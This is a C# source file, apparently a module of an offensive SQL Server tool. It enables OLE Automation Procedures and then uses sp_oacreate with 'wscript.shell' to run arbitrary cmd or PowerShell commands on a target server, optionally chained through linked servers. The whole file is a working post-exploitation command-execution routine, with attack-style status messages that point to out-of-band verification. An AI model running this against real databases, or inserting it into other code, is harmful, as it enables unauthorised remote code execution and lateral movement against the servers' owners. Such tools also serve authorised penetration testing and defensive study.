using System;

namespace SharpMSSQL.Modules
{
    /// <summary>
    /// 17.2.2 — OLE Automation (sp_OACreate + sp_OAMethod)
    /// Fire-and-forget,無 stdout。
    /// 支援 chain:整個 DECLARE+EXEC batch 當單一字串透過 EXEC AT 送到遠端。
    /// </summary>
    public static class SpOACreateModule
    {
        public static void Run(SqlSession s, string command)
        {
            if (string.IsNullOrWhiteSpace(command))
            {
                s.Sink.Error("sp_OACreate requires -c <cmd>");
                return;
            }

            s.Sink.Info("[*] Enabling OLE Automation Procedures on " +
                        (s.HasChain ? s.ChainHops[s.ChainHops.Count - 1] : s.Server));
            try
            {
                s.ExecChained("EXEC sp_configure 'show advanced options', 1; RECONFIGURE;");
                s.ExecChained("EXEC sp_configure 'Ole Automation Procedures', 1; RECONFIGURE;");
            }
            catch (Exception e)
            {
                s.Sink.Error("Enable failed: " + e.Message);
                return;
            }

            string invoke;
            if (StartsIgnoreCase(command, "cmd ") || StartsIgnoreCase(command, "cmd.exe") ||
                StartsIgnoreCase(command, "powershell") || StartsIgnoreCase(command, "powershell.exe"))
            {
                invoke = command;
            }
            else
            {
                invoke = "cmd /c " + command;
            }

            // batch 必須整段送出,@myshell 是 batch-local
            string escaped = invoke.Replace("'", "''");
            string inner =
                "DECLARE @myshell INT; " +
                "EXEC sp_oacreate 'wscript.shell', @myshell OUTPUT; " +
                "EXEC sp_oamethod @myshell, 'run', NULL, '" + escaped + "';";

            s.Sink.Info("[*] Executing (fire-and-forget): " + invoke);
            try
            {
                s.ExecChained(inner);
                s.Sink.Info("[+] Triggered (no stdout — verify via OOB channel)");
            }
            catch (Exception e)
            {
                s.Sink.Error("Execute failed: " + e.Message);
            }
        }

        static bool StartsIgnoreCase(string s, string p) { return s.StartsWith(p, StringComparison.OrdinalIgnoreCase); }
    }
}
